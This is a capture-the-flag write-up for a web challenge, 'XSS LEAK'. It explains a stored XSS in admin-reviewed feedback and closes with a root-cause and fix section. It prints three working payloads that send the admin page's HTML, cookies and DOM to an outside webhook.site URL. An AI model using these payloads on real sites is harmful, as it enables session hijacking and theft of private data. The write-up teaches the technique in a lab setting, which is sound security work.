# XSS LEAK Write-up

## Challenge Information

- Challenge name: `XSS LEAK`
- Category: Web
- Goal: leak the admin-only content and recover the flag
- Flag: `FLAG{xss_leak_vibe_dashboard_2026}`

## Vulnerability Overview

This challenge is based on stored XSS with data exfiltration.

The application includes a feature that lets users send feedback messages to an admin. According to the challenge description, every submitted feedback message is reviewed by a privileged admin shortly after submission.

That means if we can inject JavaScript into a message and have it rendered in the admin's browser, we can make the admin browser fetch internal content such as `/admin` and exfiltrate the result to a server we control.

## Step 1. Understanding the Scenario

The core clue from the challenge statement is:

- user-controlled feedback is opened by an admin
- the goal is to obtain the content of the admin-only feature

The hint also makes the intended approach fairly clear:

```text
"A shadow cannot touch the data, but it can make the data come to it."
```

In practice, this means:

- we do not directly browse the admin page ourselves
- we instead execute JavaScript in the admin's browser
- the admin browser reads the protected page and sends the data back to us

This is a classic XSS exfiltration scenario.

## Step 2. Choosing the Exfiltration Strategy

The simplest working approach is:

1. inject JavaScript into the feedback content
2. have the admin browser request `/admin`
3. read the HTML response as text
4. base64-encode the result
5. send it to a webhook endpoint

The successful payload was:

```html
<script>
    fetch('/admin')
        .then(response => response.text())
        .then(html => {
            fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73', {
                method: 'POST',
                body: JSON.stringify({
                    path: '/admin',
                    data: btoa(unescape(encodeURIComponent(html)))
                })
            });
        })
        .catch(e => {
            fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73/?err=' + btoa(e.toString()));
        });
</script>
```

Why base64 is useful here:

- it avoids breaking the request body with raw HTML characters
- it makes transporting Unicode-safe page content easier
- it lets us decode the full admin page cleanly on our side

## Step 3. Receiving the Admin Page

Once the admin bot opens the malicious message:

- the payload executes in the admin's session
- the browser requests `/admin`
- the HTML is encoded and sent to the webhook

After decoding the exfiltrated response, the flag appears in the leaked admin page:

```text
FLAG{xss_leak_vibe_dashboard_2026}
```

## Step 4. Alternative Payloads

A broader reconnaissance payload was also useful during testing:

```html
<script>
    (function() {
        var data = {
            cookie: btoa(document.cookie || "no_cookie"),
            url: btoa(location.href),
            html: btoa(unescape(encodeURIComponent(document.documentElement.outerHTML)))
        };
        fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73', {
            method: 'POST',
            mode: 'no-cors',
            body: JSON.stringify(data)
        });
    })();
</script>
```

This is helpful for:

- confirming that JavaScript execution works
- checking whether cookies are accessible
- learning which page the bot is currently viewing
- capturing the current DOM in one request

And if `<script>` tags are filtered, a smaller fallback payload is:

```html
<img src=x onerror="fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73/?c='+btoa(document.cookie))">
```

## Step 5. Why the Attack Works

The important point is that the browser enforces same-origin policy for us in a useful way here.

Because the injected JavaScript executes inside the admin's origin:

- it can make authenticated requests to `/admin`
- it can read the response body
- it can then send that data to an external webhook

So even if we cannot access `/admin` directly, the admin browser can access it on our behalf.

## Step 6. Solve Script

The helper script is available here:

- [solve.py](</d:/ctf/iahn/XSS LEAK/solve.py>)

It generates three payload variants:

1. a payload that fetches `/admin` and exfiltrates the HTML
2. a reconnaissance payload that leaks cookies, URL, and DOM
3. an `<img onerror>` fallback payload

Run it with:

```powershell
cd "d:\ctf\iahn\XSS LEAK"
python solve.py "https://webhook.site/<your-id>"
```

## Step 7. Root Cause

The root cause is that user-controlled content is rendered in an admin-visible context without proper output encoding or sanitization.

As a result, arbitrary JavaScript can execute in the admin's browser. Once that happens, any page accessible to the admin becomes readable by attacker-controlled code.

## Step 8. How to Fix It

The application should:

1. properly escape or sanitize all user-generated HTML before rendering it
2. avoid rendering raw user input directly into the DOM
3. enforce a strict Content Security Policy to reduce the impact of injected scripts
4. isolate admin review functionality if possible
5. treat all feedback content as untrusted input

In practice:

- render messages as text, not raw HTML
- strip dangerous tags and event handlers
- use CSP to block inline scripts where possible

## Conclusion

This challenge was a straightforward XSS-to-data-exfiltration scenario.

The exploitation flow was:

1. inject JavaScript into admin-reviewed feedback
2. make the admin browser fetch `/admin`
3. base64-encode the returned HTML
4. send the result to a webhook
5. decode the leaked content and recover the flag

Final flag:

```text
FLAG{xss_leak_vibe_dashboard_2026}
```
